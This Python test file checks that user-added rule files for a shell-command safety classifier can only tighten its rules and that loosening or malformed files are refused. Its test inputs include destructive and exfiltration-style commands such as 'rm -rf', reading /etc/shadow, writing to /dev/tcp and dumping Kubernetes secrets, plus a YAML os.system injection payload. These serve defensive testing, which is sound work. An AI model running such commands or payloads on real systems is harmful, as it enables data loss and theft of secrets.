"""利用者の追加（ADR-0014 決定5。REQ-36）：厳しくする向きだけ。読み取りへ足す項目・既定の項目を消す項目は読み込みで断り、既定の一覧は効いたまま。"""

from __future__ import annotations

import pytest

from commandpilot.safety.classify import Mark, load_rules
from tests.safety.classify.support import C, D, EXTERNAL, LOSS, NEVER, R, SECRET, U, default_rules, run, write_user_rules

SOURCE = "ユーザー追加ルール user-rules/linux.yaml"


def rules_with(tmp_path, linux: str | None = None, common: str | None = None):
    directory = tmp_path / "user-rules"
    directory.mkdir(parents=True)
    if linux is not None:
        write_user_rules(directory, "linux.yaml", linux)
    if common is not None:
        write_user_rules(directory, "common.yaml", common)
    return load_rules("linux", user_rules_dir=directory)


def test_no_user_rules_means_nothing_changes(tmp_path):
    assert load_rules("linux", user_rules_dir=tmp_path / "does-not-exist") == default_rules()
    assert load_rules("linux", user_rules_dir=None) == default_rules()
    empty = tmp_path / "user-rules"
    empty.mkdir()
    assert load_rules("linux", user_rules_dir=empty) == default_rules()


# ---- 足せる向き ----


def test_a_user_danger_entry_takes_effect(tmp_path):
    rules = rules_with(tmp_path, "version: 1\ndanger:\n  - {command: wipe-tool, with_any: [--all], note: 全部消す自作ツール}\n")
    assert rules.user_errors == ()
    hit = run("wipe-tool --all", rules=rules)
    assert hit.category is D
    reason = next(r for r in hit.reasons if r.section == "危険")
    assert reason.source == SOURCE and reason.item == "wipe-tool" and "全部消す自作ツール" in reason.text
    assert run("wipe-tool --dry", rules=rules).category is U  # 既定では「わからない」のまま（条件に当たらない）
    assert run("rm -rf /x", rules=rules).category is D  # 既定の一覧は効いたまま


def test_a_user_danger_entry_in_the_common_file_takes_effect_too(tmp_path):
    rules = rules_with(tmp_path, common="version: 1\ndanger:\n  - {command: wipe-tool}\n")
    assert rules.user_errors == ()
    assert run("wipe-tool", rules=rules).category is D
    assert next(r for r in run("wipe-tool", rules=rules).reasons if r.section == "危険").source == "ユーザー追加ルール user-rules/common.yaml"


def test_a_user_danger_entry_beats_the_default_read_entry(tmp_path):
    rules = rules_with(tmp_path, "version: 1\ndanger:\n  - {command: cat, args_any: ['/srv/precious/*']}\n")
    assert run("cat /srv/precious/db", rules=rules).category is D
    assert run("cat /etc/hostname", rules=rules).category is R


def test_user_external_send_commands_and_url_forms_take_effect(tmp_path):
    rules = rules_with(
        tmp_path,
        "version: 1\nmarks:\n  external_send:\n    commands:\n      - {command: upload-tool}\n    url_schemes: ['gopher:']\n",
    )
    assert rules.user_errors == ()
    assert EXTERNAL in run("upload-tool x", rules=rules).marks
    assert EXTERNAL in run("echo gopher://192.0.2.1/", rules=rules).marks
    assert EXTERNAL not in run("echo gopher://192.0.2.1/").marks
    assert EXTERNAL in run("echo https://192.0.2.1/", rules=rules).marks


def test_user_external_send_paths_take_effect_and_the_default_dev_tcp_stays(tmp_path):
    rules = rules_with(tmp_path, "version: 1\nmarks:\n  external_send:\n    paths:\n      - /mnt/uplink/*\n")
    assert rules.user_errors == ()
    assert EXTERNAL in run("cat f > /mnt/uplink/x", rules=rules).marks
    assert EXTERNAL not in run("cat f > /mnt/uplink/x").marks
    assert EXTERNAL in run("cat f > /dev/tcp/198.51.100.5/80", rules=rules).marks
    assert run("cat < /mnt/uplink/x", rules=rules).category is U


def test_user_secret_files_take_effect(tmp_path):
    rules = rules_with(
        tmp_path,
        "version: 1\nmarks:\n  secret_file:\n    paths:\n      - /opt/app/secrets.yml\n      - '*.vault'\n      - ~/.config/tool/token\n"
        "    commands:\n      - {command: show-secrets}\n",
    )
    assert rules.user_errors == ()
    for line in ("cat /opt/app/secrets.yml", "cat x/y.vault", "cat ~/.config/tool/token", "show-secrets"):
        assert SECRET in run(line, rules=rules).marks, line
        assert SECRET not in run(line).marks, line
    assert SECRET in run("cat /etc/shadow", rules=rules).marks


def test_user_connection_loss_entries_take_effect(tmp_path):
    rules = rules_with(
        tmp_path,
        "version: 1\nmarks:\n  connection_loss:\n    entries:\n      - {command: vpn-tool, subcommand: 'down', when: always}\n"
        "    unknown_path_commands: [vpn-tool]\n",
    )
    assert rules.user_errors == ()
    assert LOSS in run("vpn-tool down", rules=rules).marks
    assert LOSS in run("vpn-tool up", rules=rules).marks  # 管理の経路が分からないので、読み取り以外は全部
    assert LOSS not in run("vpn-tool down").marks


def test_user_never_ends_entries_take_effect_and_need_an_example(tmp_path):
    rules = rules_with(
        tmp_path,
        "version: 1\nmarks:\n  never_ends:\n    - {command: follow-tool, example: [{before: 'follow-tool', after: 'follow-tool --once'}]}\n",
    )
    assert rules.user_errors == ()
    result = run("follow-tool", rules=rules)
    assert NEVER in result.marks and [(e.before, e.after) for e in result.never_ends_examples] == [("follow-tool", "follow-tool --once")]
    assert NEVER not in run("timeout 5 follow-tool", rules=rules).marks
    refused = rules_with(tmp_path / "x", "version: 1\nmarks:\n  never_ends:\n    - {command: follow-tool}\n")
    assert refused.user_errors and "example" in refused.user_errors[0].message
    assert run("follow-tool", rules=refused).marks == ()


def test_user_redirect_danger_targets_take_effect(tmp_path):
    rules = rules_with(tmp_path, "version: 1\nredirect_danger_targets:\n  - /srv/*\n")
    assert rules.user_errors == ()
    assert run("echo x > /srv/data", rules=rules).category is D
    assert run("echo x > /tmp/data", rules=rules).category is C
    assert run("echo x > /etc/data", rules=rules).category is D


def test_both_files_can_be_used_together(tmp_path):
    rules = rules_with(
        tmp_path,
        "version: 1\ndanger:\n  - {command: tool-a}\n",
        "version: 1\ndanger:\n  - {command: tool-b}\n",
    )
    assert rules.user_errors == ()
    assert run("tool-a", rules=rules).category is D and run("tool-b", rules=rules).category is D


# ---- 断るもの ----


@pytest.mark.parametrize(
    ("text", "location", "message"),
    [
        ("version: 1\nread:\n  - {command: rm}\n", "read", "参照系へは追加できません"),
        ("version: 1\nchange:\n  - {command: rm}\n", "change", "変更の一覧へは追加できません"),
        ("version: 1\npipe_filters:\n  - {command: sh}\n", "pipe_filters", "パイプの右に許す道具は追加できません"),
        ("version: 1\nunisonpilot:\n  words: [x]\n", "unisonpilot", "追加できません"),
        ("version: 1\nremove:\n  - rm\n", "remove", "消す・弱める"),
        ("version: 1\ndelete:\n  danger: [rm]\n", "delete", "消す・弱める"),
        ("version: 1\ndisable: [rm]\n", "disable", "消す・弱める"),
        ("version: 1\noverride:\n  read: []\n", "override", "消す・弱める"),
        ("version: 1\nreplace: x\n", "replace", "消す・弱める"),
        ("version: 1\ndanger:\n  - {command: rm, override: true}\n", "danger の1件目", "「override」は追加できません"),
        ("version: 1\ndanger:\n  - {command: rm, remove: [-r]}\n", "danger の1件目", "「remove」は追加できません"),
        ("version: 1\nmarks:\n  heavy_read:\n    - {command: x}\n", "marks の heavy_read", "追加できません"),
        ("version: 1\nmarks:\n  remove:\n    secret_file: [x]\n", "marks の remove", "消す・弱める"),
        ("version: 1\nmarks:\n  secret_file:\n    remove: [/etc/shadow]\n", "marks.secret_file の remove", "消す・弱める"),
        ("version: 1\nsomething_new: 1\n", "something_new", "知らない項目"),
        ("version: 1\ndanger:\n  - {command: x, whatever: 1}\n", "danger の1件目", "知らない項目"),
        ("version: 1\ndanger:\n  - {command: x, when: always}\n", "when", "この区分では when は使えません"),
        ("version: 1\ndanger: x\n", "danger", "並びではありません"),
        ("version: 1\ndanger:\n  - {command: ''}\n", "command", "空の文字"),
        ("version: 1\ndanger:\n  - {command: [yes]}\n", "command", "引用符"),
        ("version: 1\nmarks:\n  external_send:\n    url_schemes: [gopher]\n", "url_schemes", ": で終わる"),
        ("danger:\n  - {command: x}\n", "version", "version: 1"),
        ("version: 2\ndanger:\n  - {command: x}\n", "version", "version: 1"),
    ],
)
def test_forms_that_loosen_or_are_unknown_are_refused_with_the_place(tmp_path, text, location, message):
    rules = rules_with(tmp_path, text)
    assert rules.user_errors, text
    shown = "\n".join(error.text() for error in rules.user_errors)
    assert location in shown and message in shown, shown
    assert all(error.file == "user-rules/linux.yaml" for error in rules.user_errors)


def test_a_refused_file_is_not_used_at_all_and_the_defaults_stay_in_force(tmp_path):
    rules = rules_with(
        tmp_path,
        "version: 1\ndanger:\n  - {command: good-tool}\nread:\n  - {command: rm}\nchange:\n  - {command: reboot}\n",
    )
    assert len(rules.user_errors) == 2
    # 正しい danger の項目も、同じファイルの誤りのせいで使わない
    assert run("good-tool", rules=rules).category is U
    # 既定の一覧は効いたまま（読み取りに足そうとした rm も、変更に下げようとした reboot も、そのまま）
    assert run("rm -rf /x", rules=rules).category is D
    assert run("rm x", rules=rules).category is C
    assert run("reboot", rules=rules).category is D
    assert run("ls", rules=rules).category is R
    assert rules.read == default_rules().read and rules.danger == default_rules().danger and rules.change == default_rules().change


def test_which_line_was_refused_is_in_the_error(tmp_path):
    rules = rules_with(tmp_path, "version: 1\ndanger:\n  - {command: ok-tool}\n  - {command: bad-tool, oops: 1}\n")
    error = rules.user_errors[0]
    assert error.file == "user-rules/linux.yaml" and "danger の2件目（bad-tool）" in error.location and "oops" in error.message
    assert error.to_dict() == {"file": error.file, "location": error.location, "message": error.message}
    assert error.file in error.text() and error.message in error.text()


def test_every_refused_item_is_reported_not_only_the_first(tmp_path):
    rules = rules_with(tmp_path, "version: 1\nread:\n  - {command: a}\nchange:\n  - {command: b}\ndanger:\n  - {command: c, oops: 1}\n")
    assert len(rules.user_errors) == 3


@pytest.mark.parametrize(
    "content",
    [b"version: 1\n  bad: [", b"- a\n- b\n", b"just a string", b"\xff\xfe\x00bad", b"", b"version: 1\ndanger: [\n", b"version: 1\ndanger: !!python/object/apply:os.system ['id']\n"],
)
def test_broken_yaml_or_a_file_that_is_not_utf8_is_an_error_and_the_defaults_stay(tmp_path, content):
    directory = tmp_path / "user-rules"
    directory.mkdir()
    (directory / "linux.yaml").write_bytes(content)
    rules = load_rules("linux", user_rules_dir=directory)
    assert len(rules.user_errors) >= 1
    assert rules.user_errors[0].file == "user-rules/linux.yaml"
    assert run("rm -rf /x", rules=rules).category is D and run("ls", rules=rules).category is R


def test_a_huge_file_is_refused(tmp_path):
    directory = tmp_path / "user-rules"
    directory.mkdir()
    (directory / "linux.yaml").write_text("version: 1\n# " + "x" * (600 * 1024) + "\n", encoding="utf-8")
    rules = load_rules("linux", user_rules_dir=directory)
    assert rules.user_errors and "大きすぎます" in rules.user_errors[0].message


def test_an_error_in_one_file_does_not_affect_the_other(tmp_path):
    rules = rules_with(tmp_path, linux="version: 1\nread:\n  - {command: x}\n", common="version: 1\ndanger:\n  - {command: tool-b}\n")
    assert [e.file for e in rules.user_errors] == ["user-rules/linux.yaml"]
    assert run("tool-b", rules=rules).category is D
    rules = rules_with(tmp_path / "y", linux="version: 1\ndanger:\n  - {command: tool-a}\n", common="not: [valid")
    assert [e.file for e in rules.user_errors] == ["user-rules/common.yaml"]
    assert run("tool-a", rules=rules).category is D


def test_a_user_file_that_is_a_directory_is_an_error(tmp_path):
    directory = tmp_path / "user-rules"
    (directory / "linux.yaml").mkdir(parents=True)
    rules = load_rules("linux", user_rules_dir=directory)
    assert rules.user_errors and rules.user_errors[0].file == "user-rules/linux.yaml"
    assert run("rm -rf /x", rules=rules).category is D


def test_the_marks_a_user_cannot_add_are_the_ones_that_loosen_nothing(tmp_path):
    """足せる印は、外への送信・秘密ファイル・接続が切れるおそれ・終わらない。重い読み取りは足せない（依頼書の足せる向きに無い）。"""
    rules = rules_with(tmp_path, "version: 1\nmarks:\n  heavy_read:\n    - {command: x}\n")
    assert rules.user_errors
    assert Mark.HEAVY_READ.label == "高負荷の参照系"


# ---- REQ-41：新しい名前つきの判定（kubectl_get_shows_secret_data）を利用者の一覧から使っても、厳しくする向きだけ ----

KUBECTL_CHECK = "kubectl_get_shows_secret_data"


def test_a_user_danger_entry_can_call_the_kubectl_secret_check(tmp_path):
    rules = rules_with(tmp_path, f"version: 1\ndanger:\n  - {{command: kubectl, check: {KUBECTL_CHECK}, note: 中身を出す形は止める}}\n")
    assert rules.user_errors == ()
    assert run("kubectl get secret db -o yaml", rules=rules).category is D
    assert run("kubectl get pods", rules=rules).category is R  # 当たらない形は読み取りのまま
    assert run("kubectl get secrets", rules=rules).category is R


def test_a_user_secret_command_entry_can_call_the_kubectl_secret_check_for_another_tool(tmp_path):
    rules = rules_with(
        tmp_path, f"version: 1\nmarks:\n  secret_file:\n    commands:\n      - {{command: my-kube, check: {KUBECTL_CHECK}, note: 自作の包み}}\n"
    )
    assert rules.user_errors == ()
    hit = run("my-kube get secret db -o yaml", rules=rules)
    assert SECRET in hit.marks
    assert any(r.source == SOURCE and r.item == "my-kube" for r in hit.reasons)
    assert SECRET not in run("my-kube get pods -o yaml", rules=rules).marks


@pytest.mark.parametrize(
    ("section", "text"),
    [
        ("read", f"read:\n  - {{command: kubectl, check: {KUBECTL_CHECK}}}\n"),
        ("change", f"change:\n  - {{command: kubectl, check: {KUBECTL_CHECK}}}\n"),
        ("pipe_filters", f"pipe_filters:\n  - {{command: kubectl, check: {KUBECTL_CHECK}}}\n"),
    ],
)
def test_the_kubectl_secret_check_cannot_be_used_to_loosen_to_a_read(tmp_path, section, text):
    rules = rules_with(tmp_path, "version: 1\n" + text)
    assert rules.user_errors and section in "\n".join(error.text() for error in rules.user_errors)
    # 断られたファイルは丸ごと使われない。既定の一覧は効いたまま
    assert run("kubectl apply -f x", rules=rules).category is not R
    assert SECRET in run("kubectl get secret db -o yaml", rules=rules).marks
    assert rules.read == default_rules().read and rules.change == default_rules().change and rules.pipe_filters == default_rules().pipe_filters


def test_the_kubectl_secret_check_only_adds_marks_or_danger_never_loosens(tmp_path):
    rules = rules_with(
        tmp_path,
        f"version: 1\ndanger:\n  - {{command: kubectl, check: {KUBECTL_CHECK}}}\n"
        f"marks:\n  secret_file:\n    commands:\n      - {{command: kubectl, check: {KUBECTL_CHECK}}}\n",
    )
    assert rules.user_errors == ()
    assert rules.read == default_rules().read and rules.change == default_rules().change
    for line in ("kubectl get secret db -o yaml", "kubectl get pods", "kubectl apply -f x", "kubectl get secrets", "kubectl delete pod x"):
        assert run(line, rules=rules).category.weight >= run(line).category.weight, line
        assert set(run(line).marks) <= set(run(line, rules=rules).marks), line
